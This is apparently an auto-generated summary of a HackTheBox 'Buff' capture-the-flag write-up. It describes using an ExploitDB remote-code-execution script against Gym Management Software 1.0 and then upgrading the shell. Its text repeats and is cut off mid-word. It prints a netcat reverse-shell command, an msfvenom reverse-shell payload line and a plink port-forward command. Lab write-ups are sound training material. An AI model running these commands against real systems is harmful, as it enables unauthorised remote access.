# BUFF | Kaosam

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-69B7EFD99CD4836E`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Buff/kaosam-Buff.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Buff/kaosam-Buff.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Port scanning results: At port 8080 we find a website, and browsing inside, in the Contact section, we discover that it uses Gym Management Software 1.0: Searching Google, we find on ExploitDB a python script for a possible RCE: https://www.exploit-db.com/exploits/48506 By downloading the exploit and starting it with the site url argument, we get a shell: The shell, however, is not interactive, as it does not allow you to move between the system folders, so using nc.exe (already present in the upload folder, if it is not present it must be transferred via SMB, or downloaded with curl): Browsing through the folders, in the desktop of the current user, shaun, we find the user flag: Proceeding

## Concept

Port scanning results: At port 8080 we find a website, and browsing inside, in the Contact section, we discover that it uses Gym Management Software 1.0: Searching Google, we find on ExploitDB a python script for a possible RCE: https://www.exploit-db.com/exploits/48506 By downloading the exploit and starting it with the site url argument, we get a shell: The shell, however, is not interactive, as it does not allow you to move between the system folders, so using nc.exe (already present in the upload folder, if it is not present it must be transferred via SMB, or downloaded with curl): Browsing through the folders, in the desktop of the current user, shaun, we find the user flag: Proceeding

## Objective

Reproduce the documented solution for BUFF | Kaosam and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- https://www.hackthebox.eu/home/users/profile/149676

## Tools

curl, netcat, python

## Phases

### analysis: https://www.hackthebox.eu/home/users/profile/149676

Port scanning results: At port 8080 we find a website, and browsing inside, in the Contact section, we discover that it uses Gym Management Software 1.0: Searching Google, we find on ExploitDB a python script for a possible RCE: https://www.exploit-db.com/exploits/48506 By downloading the exploit and starting it with the site url argument, we get a shell: The shell, however, is not interactive, as it does not allow you to move between the system folders, so using nc.exe (already present in the u

```bash
nc ADDRESS 4444 -e cmd.exe
```

**Expected:** msfvenom -p windows/shell_reverse_tcp LHOST=address LPORT=port
TFUNC=thread -b "\x00\x0d\x0a" -f python
...
plink.exe -l USERNAME -pw PASSWORD -R 8888:127.0.0.1:8888 ADDRESS

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Buff/kaosam-Buff.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Buff/kaosam-Buff.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
